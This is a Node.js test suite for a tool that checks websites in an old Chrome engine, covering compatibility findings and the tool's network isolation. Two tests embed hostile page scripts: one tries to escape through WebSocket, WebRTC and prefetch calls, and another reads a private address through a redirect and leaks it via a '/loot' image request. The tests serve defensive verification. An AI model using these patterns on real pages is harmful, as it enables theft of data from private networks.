// These tests open small broken sites in the real old engine. They need Linux and download the engine once.
import assert from 'node:assert/strict';
import { spawn, spawnSync } from 'node:child_process';
import { createSocket } from 'node:dgram';
import { existsSync, mkdtempSync, readdirSync } from 'node:fs';
import { createServer } from 'node:http';
import { createServer as createTcp } from 'node:net';
import { networkInterfaces, tmpdir } from 'node:os';
import { join } from 'node:path';
import { after, before, test } from 'node:test';
import { fileURLToPath } from 'node:url';
import { check } from '../../src/index.js';
import { getEngine } from '../../src/engines.js';

const screen = process.env.SCREEN ?? '63';
const sandbox = !process.env.OLD_SCREEN_DOCTOR_NO_SANDBOX;
const site = (name) => fileURLToPath(new URL(`../sites/${name}`, import.meta.url));
const run = async (name, o) => (await check(site(name), { screen, sandbox, wait: 1, ...o })).result;
const find = (r, id) => r.findings.find((f) => f.id === id);
/** A test that only makes sense for engines older than this version. */
const olderThan = (version) => (Number(screen) < version ? test : test.skip);

before(() => getEngine(Number(screen)));

olderThan(64)('the libraries that today\'s Linux may lack come along with the browser', async () => {
  // The first run on GitHub failed here: our own computer happened to have the second one installed.
  const { libraries } = await getEngine(Number(screen));
  assert.deepEqual(['libgconf-2.so.4', 'libdbus-glib-1.so.2'].filter((f) => !existsSync(join(libraries, f))), []);
});

test('a healthy page passes with nothing to say', async () => {
  const r = await run('healthy');
  assert.equal(r.drawn, true);
  assert.deepEqual(r.findings, []);
});

olderThan(80)('new syntax: blank, named with its line, and proved', async () => {
  const r = await run('syntax');
  assert.equal(r.drawn, false);
  assert.deepEqual(r.proof, { with: 'scripts', drew: true, errorsBefore: 1, errorsAfter: 0 });
  const f = find(r, 'script-refused');
  assert.match(f.detail, /optional chaining.*Chrome 80.*nullish/);
  assert.match(f.where, /^\/app\.js:3:24$/);
  assert.match(f.evidence, /shop\.hours\?\.monday/);
});

olderThan(80)('many scripts with the same illness are one finding', async () => {
  const f = (await run('many')).findings.filter((x) => x.id === 'script-refused');
  assert.equal(f.length, 1);
  assert.match(f[0].title, /^4 scripts/);
  assert.deepEqual(f[0].details.map((d) => d.file), ['/a.js', '/b.js', '/c.js', '/d.js']);
});

olderThan(73)('names the next problem too, which only shows once the scripts can be read', async () => {
  const r = await run('second');
  assert.equal(r.proof.with, 'scripts and stand-ins');
  assert.equal(r.proof.drew, true);
  const f = find(r, 'missing-built-in');
  assert.match(f.title, /Object\.fromEntries\(\)/);
  assert.match(f.detail, /after the scripts above are translated/);
});

olderThan(92)('a missing built-in: blank, named, and proved with a stand-in', async () => {
  const r = await run('builtin');
  assert.equal(r.drawn, false);
  assert.equal(r.proof.with, 'scripts and stand-ins');
  assert.equal(r.proof.drew, true);
  const f = find(r, 'missing-built-in');
  assert.match(f.title, /at\(\)/);
  assert.match(f.where, /^\/app\.js:2:/);
  assert.equal(find(r, 'script-refused'), undefined);
});

olderThan(110)('a built-in from 2023 is found in every engine we have', async () => {
  const r = await run('newer');
  assert.equal(r.drawn, false);
  assert.equal(r.proof.drew, true);
  assert.match(find(r, 'missing-built-in').title, /toSorted\(\)/);
  assert.match(find(r, 'missing-built-in').detail, /Chrome 110/);
});

olderThan(64)('import.meta in a module: blank, named and proved', async () => {
  const r = await run('module');
  assert.equal(r.drawn, false);
  assert.match(find(r, 'script-refused').detail, /import\.meta \(new in Chrome 64\)/);
  assert.equal(r.proof.drew, true);
});

olderThan(66)('a script inside the page gets the line of the page', async () => {
  const r = await run('inline');
  assert.equal(r.drawn, false);
  assert.match(find(r, 'script-refused').title, /inside the page/);
  assert.match(find(r, 'script-refused').where, /:3:\d+$/);
  assert.equal(r.proof.drew, true);
});

olderThan(84)('styles: finds what is really lost and stays quiet about what has a plan B', async () => {
  const r = await run('styles');
  assert.equal(r.drawn, true);
  const titles = r.findings.map((f) => f.title);
  assert.ok(titles.includes('Space between items is missing'), titles.join());
  assert.ok(titles.some((t) => /:focus-visible/.test(t)), titles.join());
  assert.ok(titles.includes('inset is ignored'), titles.join());
  if (Number(screen) < 79) { // clamp() came with 79
    const trap = r.findings.find((f) => /var\(\)/.test(f.detail));
    assert.match(trap.title, /clamp\(\)/);
    assert.match(trap.evidence, /^body/);
  }
  assert.ok(!r.findings.some((f) => /^header/.test(f.evidence ?? '')), 'the older value in another rule was not seen');
  // The page asks for the old engine's permission first, with @supports. From 66 on the answer is yes, and then the style is really missed.
  assert.ok(!r.findings.some((f) => /^h1/.test(f.evidence ?? '') || (Number(screen) < 66 ? /aspect-ratio|colour|webkit/ : /colour|webkit/).test(f.title)), titles.join());
});

olderThan(99)('styles inside @layer are lost', async () => {
  const f = find(await run('layers'), 'style-block-ignored');
  assert.equal(f.level, 'likely-wrong');
  assert.match(f.detail, /holds 6 rules, which is most of the styles/);
});

test('small text is pointed out, with the guide it comes from', async () => {
  const f = find(await run('small'), 'small-text');
  assert.equal(f.level, 'please-check');
  assert.match(f.detail, /1 of 2 .* LG/);
  assert.match(f.evidence, /12 px: Fresh/);
});

test('an empty page is blank, but is not blamed on age', async () => {
  const r = await run('empty');
  assert.equal(r.drawn, false);
  assert.equal(r.proof, null);
  assert.match(find(r, 'blank-screen').detail, /no cause to do with its age/);
});

test('a script the engine never runs is not reported', async () => {
  assert.deepEqual((await run('fallback')).findings, []);
});

test('nothing is ever sent: a POST is stopped and mentioned', async () => {
  const r = await run('post');
  assert.ok(r.notChecked.some((n) => /1 request that sends data \(POST \/count\)/.test(n)), r.notChecked.join());
});

let server, address, asked = [];
before(async () => {
  server = createServer((q, s) => {
    asked.push(q.url);
    if (q.url === '/') return s.writeHead(302, { location: '/home', 'set-cookie': 'a=1' }).end();
    if (q.url === '/home') return s.writeHead(200, { 'content-type': 'text/html', 'content-security-policy': "upgrade-insecure-requests; script-src 'self'" }).end('<!doctype html><title>Home</title><body style="font:60px sans-serif"><p id="p">Waiting</p><script src="/a.js"></script>');
    if (q.url === '/a.js') return s.writeHead(301, { location: '/b.js' }).end();
    if (q.url === '/b.js') return s.writeHead(200, { 'content-type': 'text/javascript' }).end('document.getElementById("p").textContent = "Good morning";');
    if (q.url === '/slow') return undefined;
    return s.writeHead(404).end();
  });
  await new Promise((ok) => server.listen(0, '127.0.0.1', ok));
  address = `http://127.0.0.1:${server.address().port}`;
});
after(() => { server.closeAllConnections(); server.close(); });

test('follows a redirect, and an upgrade rule does not break a local server', async () => {
  const { result } = await check(`${address}/`, { screen, sandbox });
  assert.equal(result.drawn, true);
  assert.deepEqual(result.findings, []);
  assert.ok(asked.includes('/a.js'));
});

test('a page without its style file gets no verdict', async (t) => {
  const s = createServer((q, r) => (q.url === '/' ? r.writeHead(200, { 'content-type': 'text/html' }).end('<!doctype html><link rel="stylesheet" href="/s.css"><h1>Good morning</h1>') : q.socket.destroy()));
  await new Promise((ok) => s.listen(0, '127.0.0.1', ok)); t.after(() => { s.closeAllConnections(); s.close(); });
  const { result } = await check(`http://127.0.0.1:${s.address().port}/`, { screen, sandbox });
  assert.equal(result.complete, false);
  assert.ok(result.findings.some((f) => f.id === 'page-incomplete'));
});

test('a blank page whose script did not arrive is not blamed on age and nothing is proved', async (t) => {
  let asked = 0; // the script fails for the first look and would arrive for a second one
  const s = createServer((q, r) => {
    if (q.url === '/') return r.writeHead(200, { 'content-type': 'text/html' }).end('<!doctype html><div id="r"></div><script src="/a.js"></script>');
    asked += 1;
    return asked <= 2 ? q.socket.destroy() : r.writeHead(200, { 'content-type': 'text/javascript' }).end('document.getElementById("r").innerHTML = "<h1>Good morning</h1>";');
  });
  await new Promise((ok) => s.listen(0, '127.0.0.1', ok)); t.after(() => { s.closeAllConnections(); s.close(); });
  const { result } = await check(`http://127.0.0.1:${s.address().port}/`, { screen, sandbox, wait: 1 });
  assert.equal(result.complete, false);
  assert.equal(result.proof, null);
  assert.equal(result.summary.likelyWrong, 0);
});

test('a live feed that never ends does not hold the page up', async (t) => {
  const s = createServer((q, r) => (q.url === '/' ? r.writeHead(200, { 'content-type': 'text/html' }).end('<!doctype html><h1>Good morning</h1><script>new EventSource("/feed")</script>') : r.writeHead(200, { 'content-type': 'text/event-stream' }).write('data: 1\n\n')));
  await new Promise((ok) => s.listen(0, '127.0.0.1', ok)); t.after(() => { s.closeAllConnections(); s.close(); });
  const start = Date.now();
  const { result } = await check(`http://127.0.0.1:${s.address().port}/`, { screen, sandbox, wait: 1 });
  assert.deepEqual([result.complete, result.drawn, result.findings.length], [true, true, 0]);
  assert.ok(Date.now() - start < 15000);
});

test('a fault that comes a little later is still seen', async (t) => {
  const s = createServer((q, r) => r.writeHead(q.url === '/' ? 200 : 404, { 'content-type': 'text/html' }).end('<!doctype html><h1>Good morning</h1><script>setTimeout(function () { document.createElement("canvas").getContext("2d").roundRect(0, 0, 1, 1, 1); }, 2000)</script>'));
  await new Promise((ok) => s.listen(0, '127.0.0.1', ok)); t.after(() => { s.closeAllConnections(); s.close(); });
  const { result } = await check(`http://127.0.0.1:${s.address().port}/`, { screen, sandbox, prove: false });
  if (Number(screen) < 99) assert.match(find(result, 'missing-built-in').title, /roundRect/); else assert.deepEqual(result.findings, []);
});

test('the old browser cannot get out by itself: no direct sockets, no video-call packets, no early lookups', async (t) => {
  let packets = 0, sockets = 0;
  const udp = createSocket('udp4'); udp.on('message', () => { packets += 1; });
  await new Promise((ok) => udp.bind(0, '127.0.0.1', ok));
  const tcp = createTcp((c) => { sockets += 1; c.destroy(); });
  await new Promise((ok) => tcp.listen(0, '127.0.0.1', ok));
  const own = Object.values(networkInterfaces()).flat().find((i) => i.family === 'IPv4' && !i.internal)?.address ?? '127.0.0.1';
  const udp2 = createSocket('udp4'); udp2.on('message', () => { packets += 1; });
  await new Promise((ok) => udp2.bind(0, '0.0.0.0', ok));
  const [u, u2, p] = [udp.address().port, udp2.address().port, tcp.address().port];
  const html = `<!doctype html><title>x</title><link rel="preconnect" href="http://127.0.0.1:${p}"><h1 style="font-size:90px">Good morning</h1><p id="o">no</p><script>
    try { new WebSocket('ws://127.0.0.1:${p}/'); } catch (e) {}
    try { new WebSocket('ws://localhost:${p}/'); } catch (e) {}
    function call(w) {
      try { var P = w.RTCPeerConnection || w.webkitRTCPeerConnection; var r = new P({ iceServers: [{ urls: 'stun:127.0.0.1:${u}' }, { urls: 'stun:${own}:${u2}' }, { urls: 'turn:${own}:${p}?transport=tcp', username: 'a', credential: 'b' }] }); r.createDataChannel('x'); r.createOffer().then(function (o) { return r.setLocalDescription(o); }); } catch (e) {}
    }
    call(window);
    var f = document.createElement('iframe'); document.body.appendChild(f); call(f.contentWindow);
    var g = document.createElement('iframe'); g.srcdoc = '<script>parent.call(window)<\\/script>'; document.body.appendChild(g);
    try { var n = window.open('about:blank'); if (n) call(n); } catch (e) {}
    var s = document.createElement('iframe'); s.setAttribute('sandbox', 'allow-same-origin'); document.body.appendChild(s); call(s.contentWindow);
    for (var i = 0; i < window.length; i++) call(window[i]);
    var j = document.createElement('iframe'); j.src = 'javascript:parent.call(window)'; document.body.appendChild(j);
    ['http://127.0.0.1:${p}/x', '//localhost:${p}/x'].forEach(function (h) { ['prefetch', 'dns-prefetch', 'preconnect', 'prerender', 'manifest'].forEach(function (r) { var k = document.createElement('link'); k.rel = r; k.href = h; document.head.appendChild(k); }); });
    navigator.sendBeacon && navigator.sendBeacon('http://127.0.0.1:${p}/b', 'x');
    var l = document.createElement('a'); l.href = '/window'; l.target = '_blank'; document.body.appendChild(l); l.click();
    var b = new Blob(['try { new WebSocket("ws://127.0.0.1:${p}/") } catch (e) {}']); try { new Worker(URL.createObjectURL(b)); } catch (e) {}
  </script>`;
  const site = createServer((q, r) => r.writeHead(q.url === '/' ? 200 : 404, { 'content-type': 'text/html' }).end(html));
  await new Promise((ok) => site.listen(0, '127.0.0.1', ok));
  t.after(() => { udp.close(); udp2.close(); tcp.close(); site.closeAllConnections(); site.close(); });
  const { result } = await check(`http://127.0.0.1:${site.address().port}/`, { screen, sandbox, prove: false });
  assert.equal(result.drawn, true);
  t.diagnostic(`${packets} packets, ${sockets} sockets`);
  // Without the box there is no promise about video calls, and the README says so.
  assert.deepEqual({ packets: sandbox ? packets : 0, sockets }, { packets: 0, sockets: 0 });
});

test('a frame of another site cannot read a private address through a redirect', async (t) => {
  const got = [];
  const open = async (f) => { const s = createServer(f); await new Promise((ok) => s.listen(0, '127.0.0.1', ok)); t.after(() => { s.closeAllConnections(); s.close(); }); return `http://127.0.0.1:${s.address().port}`; };
  const secret = await open((q, r) => { got.push('asked'); r.writeHead(200, { 'content-type': 'text/plain', 'access-control-allow-origin': '*' }).end('router page'); });
  const home = await open((q, r) => {
    if (q.url === '/r') return r.writeHead(302, { location: `${secret}/` }).end();
    if (q.url.startsWith('/loot')) { got.push(q.url); return r.end(); }
    return r.writeHead(200, { 'content-type': 'text/html' }).end(`<!doctype html><h1>Good morning</h1><script>['/r', '${secret}/'].forEach(function (u) { fetch(u).then(function (a) { return a.text(); }).then(function (x) { new Image().src = '/loot?' + x; }); });</script>`);
  });
  await check(`${home}/`, { screen, sandbox, wait: 1, prove: false });
  assert.deepEqual(got, []);
  await check(`${home}/`, { screen, sandbox, wait: 1, prove: false, alsoAllow: [secret] });
  assert.ok(got.includes('/loot?router%20page'));
});

for (const signal of ['SIGTERM', 'SIGKILL']) test(`a run that is stopped with ${signal} leaves no browser behind`, async (t) => {
  const s = createServer((q, r) => (q.url === '/' ? r.writeHead(200, { 'content-type': 'text/html' }).end('<!doctype html><h1>x</h1><script src="/never.js"></script>') : undefined));
  await new Promise((ok) => s.listen(0, '127.0.0.1', ok)); t.after(() => { s.closeAllConnections(); s.close(); });
  const here = mkdtempSync(join(tmpdir(), 'osd-stop-'));
  const cli = fileURLToPath(new URL('../../src/cli.js', import.meta.url));
  const p = spawn(process.execPath, [cli, 'check', `http://127.0.0.1:${s.address().port}/`, '--screen', screen, ...(sandbox ? [] : ['--no-sandbox'])], { env: { ...process.env, TMPDIR: here }, stdio: 'ignore' });
  const mine = () => spawnSync('pgrep', ['-f', `user-data-dir=${here}`]).stdout.toString().trim();
  await new Promise((ok, no) => { s.once('request', ok); p.once('exit', (code) => no(new Error(`the check ended by itself with code ${code}`))); });
  assert.notEqual(mine(), '');
  p.kill(signal);
  await new Promise((ok) => p.once('exit', ok));
  await new Promise((ok) => setTimeout(ok, 300));
  assert.equal(mine(), '');
  // After SIGKILL nothing of ours can run any more, so the temporary folder stays until the system clears it.
  if (signal === 'SIGTERM') assert.deepEqual(readdirSync(here).filter((f) => f.startsWith('old-screen-doctor')), []);
});

test('two checks at once work', async () => {
  const [a, b] = await Promise.all([run('healthy'), run('small')]);
  assert.deepEqual([a.findings.length, b.findings.length], [0, 1]);
});

test('a page that cannot be fetched is an error, not a finding', async () => {
  await assert.rejects(check('http://127.0.0.1:9/', { screen, sandbox }), /could not be fetched/);
});
